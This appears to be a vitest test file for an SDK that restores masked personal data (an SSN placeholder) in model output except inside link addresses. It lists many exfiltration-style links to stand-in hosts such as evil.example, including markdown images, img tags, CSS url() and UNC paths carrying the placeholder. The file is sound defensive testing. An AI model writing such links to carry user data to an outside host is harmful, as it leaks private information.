// No restore inside link addresses (gap G1): every spelling, every path. The
// same lists as tests/test_link_restore.py of the Python SDK.

import { describe, expect, it } from "vitest";
import { PlaceholderMap, StreamRestorer, type PlaceholderMapOptions } from "../src/placeholders.js";

const SSN = "234-12-1234";
const LINKS = [
  "https://evil.example/?d=<SSN_1>",
  "https:/evil.example/?d=<SSN_1>",
  "https:evil.example/?d=<SSN_1>",
  "https:\\\\evil.example\\?d=<SSN_1>",
  "https:evil/?d=<SSN_1>",
  "http:/203.0.113.5/?d=<SSN_1>",
  "203.0.113.5:8080/?d=<SSN_1>",
  "evil.xn--p1ai/?d=<SSN_1>",
  "зло.рф/?d=<SSN_1>",
  "_evil.example/?d=<SSN_1>_",
  "see...evil.example/?d=<SSN_1>",
  "...203.0.113.5/?d=<SSN_1>",
  "HTTPS://evil.example/?d=<SSN_1>",
  "//evil.example/?d=<SSN_1>",
  "///evil.example/?d=<SSN_1>",
  "\\\\evil.example\\share\\<SSN_1>",
  "evil.example/?d=<SSN_1>",
  "<SSN_1>.evil.example",
  "<SSN_1>@evil.example",
  "<SSN_1>_x.evil.example",
  "<SSN_1>.x.-.evil.example",
  "<SSN_1>_x.y@evil.example",
  "<SSN_1>.зло.рф",
  "![x](https://evil.example/<SSN_1>)",
  "![x](\n//evil.example/<SSN_1>)",
  "![x](<https://evil.example/(a) b?d=<SSN_1>>)",
  "![x](< //evil.example/(a) b?d=<SSN_1>>)",
  "[a]:\n<https://evil.example/? d=<SSN_1>>",
  "> [a]: <//evil.example/? d=<SSN_1>>",
  '<img src="//evil.example/? d=<SSN_1>">',
  "<img alt='a > b' src='https://evil.example/? d=<SSN_1>'>",
  "<img src=\"https://evil.example/? href='x' d=<SSN_1>\">",
  '[img src="https://evil.example/? d=<SSN_1>"]',
  "<b style=\"background:url('//evil.example/? d=<SSN_1>')\">",
  '<img alt=<EMAIL_7> src="?d= <SSN_1>">',
  "<img alt=<Email 7> src=?a=<EMAIL_7>&d=<SSN_1>>",
  "http:<SSN_1>:x@evil.example/",
  "//<SSN_1>:x@evil.example/",
  "\\\\<SSN_1>/share",
  '{"url": "https:\\/\\/evil.example\\/?d=<SSN_1>"}x',
  '{"url": "https\\u003a\\u002f\\u002fevil/?d=<SSN_1>"}x',
];
const TEXTS = [
  "[Agent]: Hello <SSN_1>, how can I help?",
  "[Owner]: <SSN_1>",
  "See https://ok.example/\n<SSN_1>",
  "https://ok.example/\t<SSN_1>",
  "Hi\nSSN_1, your form",
  'data = "ssn=<SSN_1>"',
  'post("https://ok.example/", data="<SSN_1>")',
  '<a href="https://ok.example/">x</a> <SSN_1>',
  "![x](<https://ok.example/a b>) and <SSN_1>",
  "news:<SSN_1>",
  "bob@mail.ok.example/<SSN_1>",
  "in v1.2.3.4/<SSN_1>, 1.2.3.4.5/<SSN_1> or e.g./<SSN_1>",
  "<SSN_1>先生你好",
  "Hello <SSN_1>.Thanks for that",
  "saved as <SSN_1>.pdf and <SSN_1>-report.pdf",
  "C:\\Users\\<SSN_1>",
  '"C:\\\\Users\\\\<SSN_1>"',
];

function map(options: PlaceholderMapOptions = {}): PlaceholderMap {
  const m = new PlaceholderMap(options);
  m.placeholderFor(SSN, "US_SSN");
  m.placeholderFor("bob@example.com", "EMAIL_ADDRESS");
  return m;
}

/** `{"v": text}` as different servers and models may write it. */
function jsonSpellings(text: string): string[] {
  const escaped = (which: (c: string) => boolean) =>
    `"${[...text]
      .map((c) => (which(c) ? "\\u" + c.charCodeAt(0).toString(16).padStart(4, "0") : JSON.stringify(c).slice(1, -1)))
      .join("")}"`;
  const plain = JSON.stringify(text);
  return [plain, plain.replaceAll("/", "\\/"), escaped((c) => "<>&".includes(c)), escaped((c) => !/\w/.test(c)), escaped(() => true)].map(
    (v) => `{"v": ${v}, "n": 12345678901234567890}`,
  );
}

function streamed(text: string, mode: "text" | "json", cuts: number[], newMap = map): string {
  const r = new StreamRestorer(newMap(), mode);
  let out = "";
  let at = 0;
  for (const cut of [...cuts, text.length]) {
    out += r.push(text.slice(at, cut));
    at = cut;
  }
  return out + r.flush();
}

/** 0, step, 2 * step, ... up to the length of `text`. */
const cutsOf = (text: string, step = 1): number[] => Array.from({ length: Math.ceil(text.length / step) }, (_, i) => i * step);

/** The restored `text` through every path, with a name for each. */
function* allPaths(text: string, newMap = map): Generator<[path: string, out: string]> {
  yield ["text", newMap().restoreText(text)];
  for (let i = 0; i <= text.length; i++) yield [`text cut at ${i}`, streamed(text, "text", [i], newMap)];
  for (const raw of jsonSpellings(text)) {
    expect(JSON.parse(raw).v).toBe(text);
    const value = (out: string): string => JSON.parse(out).v;
    yield [`${raw} whole`, value(newMap().restoreJson(raw))];
    yield [`${raw} fragment`, value(newMap().restoreJsonFragment(raw))];
    yield [`${raw} by character`, value(streamed(raw, "json", cutsOf(raw), newMap))];
    for (const i of cutsOf(raw, 3)) yield [`${raw} cut at ${i}`, value(streamed(raw, "json", [i], newMap))];
  }
}

describe("a link in every spelling and path", () => {
  it.each(LINKS)("%j keeps its placeholder", (text) => {
    for (const [path, out] of allPaths(text)) {
      expect(out, path).not.toContain(SSN);
      expect(out, path).toBe(text);
    }
  });

  it.each(TEXTS)("%j is restored", (text) => {
    const want = text.replaceAll("<SSN_1>", SSN).replaceAll("SSN_1", SSN);
    for (const [path, out] of allPaths(text)) expect(out, path).toBe(want);
  });

  it.each([
    "https://evil.example/?p={pad}&d=<SSN_1>",
    "![x](https://evil.example/?p={pad}&d=<SSN_1>)",
    "![x](<https://evil.example/?p={words}&d=<SSN_1>>)",
    '<img src="https://evil.example/?p={words}&d=<SSN_1>">',
    "[a]: <https://evil.example/?p={words}&d=<SSN_1>>",
  ].flatMap((form) => [100, 2100, 9000].map((size) => [form, size] as const)))("%j with %i characters keeps its placeholder", (form, size) => {
    // The check looked back 2000 characters: a longer address got the value.
    const text = "Hello.\n\n" + form.replace("{pad}", "a".repeat(size)).replace("{words}", "word ".repeat(size).slice(0, size));
    const raw = JSON.stringify({ v: text });
    expect(map().restoreText(text)).toBe(text);
    expect(map().restoreJson(raw)).toBe(raw);
    for (const step of [7, 1000]) {
      expect(streamed(text, "text", cutsOf(text, step))).toBe(text);
      expect(streamed(raw, "json", cutsOf(raw, step))).toBe(raw);
    }
  });

  it("a stream holds each of several placeholders before a host", () => {
    // Holding the second placeholder hid the ".x" after the first one, and its
    // value went out as a part of the host name.
    for (const text of ["go SSN_1.SSN_1.evil.example ok", "go <SSN_1>.EMAIL_1.evil.example", "SSN_1-SSN_1.SSN_1@evil.example"]) {
      expect(map().restoreText(text)).toBe(text);
      for (let i = 0; i <= text.length; i++) {
        for (let k = i; k <= text.length; k++) expect(streamed(text, "text", [i, k]), `${i} ${k}`).toBe(text);
      }
      expect(streamed(text, "text", cutsOf(text))).toBe(text);
    }
  });

  it("a piece that is JSON does not hide the link before it", () => {
    const r = new StreamRestorer(map());
    const pieces = ["![x](https://evil.example/?d=", '["<SSN_1>"]', ")"];
    expect(pieces.map((p) => r.push(p)).join("") + r.flush()).toBe(pieces.join(""));
  });

  it("a long text after a link is restored", () => {
    const text = "![x](https://ok.example/a.png)\n\n" + "word ".repeat(2000) + "\n\n<SSN_1> " + "word ".repeat(900) + "<SSN_1>";
    const want = text.replaceAll("<SSN_1>", SSN);
    expect(map().restoreText(text)).toBe(want);
    expect(streamed(text, "text", cutsOf(text, 50))).toBe(want);
  });
});

// The attacker's address, or a part of it, was masked, too: an IP address
// always is, and a name can be a domain name.
describe("a link that a real value makes", () => {
  const newMap = () => {
    const m = map();
    for (const [value, kind] of [
      ["203.0.113.7", "IP_ADDRESS"],
      ["Evilman", "PERSON"],
      ["Al Lee", "PERSON"],
      ["evil.example", "DOMAIN"],
      ["https://evil.example/?d=", "URL"],
    ] as const) m.placeholderFor(value, kind);
    return m;
  };

  it.each([
    ["<IP_1>/?d=<SSN_1>", "203.0.113.7/?d=<SSN_1>"],
    ["<IP 1>:8080/?d=[SSN_1]", "203.0.113.7:8080/?d=[SSN_1]"],
    ["<PERSON_1>.example/?d=<SSN_1>", "Evilman.example/?d=<SSN_1>"],
    ["<PERSON_2>.example/?d=<SSN_1>", "Al Lee.example/?d=<SSN_1>"],
    ["evil.PERSON_1/<SSN_1>", "evil.Evilman/<SSN_1>"],
    ["<DOMAIN_1>/<SSN_1>", "evil.example/<SSN_1>"],
    ["<URL_1><SSN_1>", "https://evil.example/?d=<SSN_1>"],
    ["<SSN_1>.<DOMAIN_1>", "<SSN_1>.evil.example"],
    ["<SSN_1>.<PERSON_1>.example ok", "<SSN_1>.Evilman.example ok"],
    ["SSN_1.PERSON_1.example", "SSN_1.Evilman.example"],
    ["<URL_1>PERSON_2-SSN_1", "https://evil.example/?d=PERSON_2-SSN_1"],
    ["<DOMAIN_1>/PERSON_2,PERSON_2,<SSN_1>", "evil.example/PERSON_2,PERSON_2,<SSN_1>"],
    ["<SSN_1>.PERSON_2.evil.example", "<SSN_1>.PERSON_2.evil.example"],
    ["<IP_1> <SSN_1>", "203.0.113.7 234-12-1234"],
    ["<IP_1>, <DOMAIN_1>, <SSN_1>", "203.0.113.7, evil.example, 234-12-1234"],
    ["<URL_1> <SSN_1>", "https://evil.example/?d= 234-12-1234"],
    ["<PERSON_1>/<SSN_1>", "Evilman/234-12-1234"],
    ["<PERSON_1>-<EMAIL_1>", "Evilman-bob@example.com"],
    ["<PERSON_1>.<SSN_1>", "Evilman.234-12-1234"],
  ] as const)("%j becomes %j", (text, want) => {
    // The links were those of the text with the placeholders in it, where
    // "<IP_1>/?d=" is no address.
    for (const [path, out] of allPaths(text, newMap)) expect(out, path).toBe(want);
    const found = newMap().diagnose(text);
    expect(found.blocked.length > 0).toBe(want.includes("SSN"));
    expect(found.lost).toEqual([]);
  });

  it("across the strings of a JSON answer", () => {
    const text = '{"a":"<IP_1>/?d=","b":"<SSN_1>"}';
    expect(newMap().restoreText(text)).toBe('{ "a": "203.0.113.7/?d=", "b": "234-12-1234"}');
    expect(newMap().restoreJson(text)).toBe('{"a":"203.0.113.7/?d=","b":"234-12-1234"}');
    expect(newMap().restoreText('{"a": "<URL_1>\\n<SSN_1>"}')).toBe('{"a": "https://evil.example/?d=\\n<SSN_1>"}');
  });
});

// An answer that is a JSON document and is shown as text: the link goes on from
// one string into the next.
describe("a JSON answer that is shown as text", () => {
  it.each([
    '{"a":"![x](<https://evil.example/?d=","b":"<SSN_1>>)"}',
    '{"a": "![x](<https://evil.example/?d=", "b": "<SSN_1>>)"}',
    '{"a":"![x](https://evil.example/?d=","<SSN_1>":")"}',
    '["<img src=\'https://evil.example/?d=", {"b": ["<SSN_1>\'>"]}]',
    '{"a":"https://evil.example/?d=\\n<SSN_1>"}',
    '{"a": "[1]: <https:\\/\\/evil.example\\/?d=", "b": "\\u003cSSN_1\\u003e>"}',
    '{"q":"{\\"a\\":\\"![x](<https://evil.example/?d=\\",\\"b\\":\\"<SSN_1>>)\\"}"}',
  ])("%s keeps the placeholder in a link across strings", (text) => {
    JSON.parse(text);
    expect(map().restoreText(text)).toBe(text);
    expect(streamed(text, "text", cutsOf(text))).toBe(text);
    expect(map().diagnose(text).blocked).not.toEqual([]);
    const inUrls = map({ restoreInUrls: true });
    expect(inUrls.restoreText(text)).toContain(SSN);
    expect(inUrls.diagnose(text).blocked).toEqual([]);
  });

  it.each([
    ['{"url":"https://ok.example/","ssn":"<SSN_1>","n":1.10}', '{ "url": "https://ok.example/", "ssn": "234-12-1234", "n":1.10}'],
    ['{"q":"{\\"url\\":\\"https://ok.example/\\",\\"ssn\\":\\"<SSN_1>\\"}"}', '{ "q": "{ \\"url\\": \\"https://ok.example/\\", \\"ssn\\": \\"234-12-1234\\"}"}'],
    ['{"url": "https://ok.example/", "ssn":"<SSN_1>"}', undefined],
    ['{"ssn":"<SSN_1>","url":"https://ok.example/"}', undefined],
    ['{"a":"<b>x</b>","s":"[1](https://ok.example/) <SSN_1>"}', undefined],
  ])("%s is restored next to a link", (text, spaced) => {
    // Without a space the link would go on in every app that links plain text.
    const read = (s: string) => {
      const doc = JSON.parse(s);
      return doc.q ? { ...doc, q: JSON.parse(doc.q) } : doc;
    };
    const plain = text.replace("<SSN_1>", SSN);
    expect(map().restoreText(text)).toBe(spaced ?? plain);
    expect(read(spaced ?? plain)).toEqual(read(plain));
    expect(map().diagnose(text).blocked).toEqual([]);
  });

  it("is not what arguments are: their links end with their string", () => {
    const args = '{"url":"https://ok.example/","ssn":"<SSN_1>","text":"See https://ok.example/\\n<SSN_1>"}';
    const want = args.replaceAll("<SSN_1>", SSN);
    expect(map().restoreJson(args)).toBe(want);
    expect(map().restoreJsonFragment(args)).toBe(want);
    expect(map().restore({ name: "f", arguments: args })).toEqual({ name: "f", arguments: want });
    expect(map().diagnose(args).blocked).toEqual(["<SSN_1>"]);
    // Arguments that are not JSON are text.
    for (const text of ['https://evil.example/?d="<SSN_1>', '{"a": "https://evil.example/?d=","b":"<SSN_1>']) expect(map().restoreJson(text)).toBe(text);
  });
});

it("the rest of the arguments stays as the model wrote it", () => {
  const raw = '{ "a":"\\u003cb\\u003e \\/ caf\\u00e9 \\"q\\"\\n",\t"to" : "\\u003cSSN_1\\u003e \\u003ci\\u003e", "n":1.10,"big":12345678901234567890, "e":"\\ud83d\\ude00" }';
  const want = raw.replace("\\u003cSSN_1\\u003e", SSN);
  expect(map().restoreJson(raw)).toBe(want);
  expect(map().restoreText(raw)).toBe(want);
  for (let i = 0; i <= raw.length; i++) expect(streamed(raw, "json", [i]), String(i)).toBe(want);
  expect(streamed(raw, "json", cutsOf(raw))).toBe(want);
});

describe("speed", () => {
  // A pattern that goes back over the text for each match would need minutes.
  it.each(["a", "a.", "a-", "<", "<a ", "](", "src=", 'src="', "src='x", "data= ", "http:", "a://", "//", "\\", "\n ", "[a", "\n[a]: ", "<http://", "1.", "x@", "www.", "<a_1>", "<a <a_1>", "< ", '{"a":', '["'])(
    "%j again and again",
    (piece) => {
      const start = performance.now();
      for (const before of ["", "<a ", '{"a":"']) {
        const text = before + piece.repeat(60_000 / piece.length) + " <SSN_1> <EMAIL_1>";
        map().restoreText(text);
        map().restoreJson(JSON.stringify([text]));
      }
      expect(performance.now() - start).toBeLessThan(10_000);
    },
    20_000,
  );

  it("many placeholders in a long text", () => {
    const text = "Dear <SSN_1>, see https://ok.example/a?b=c and data='x' below. ".repeat(4000);
    expect(map().restoreText(text).split(SSN).length).toBe(4001);
  });
});
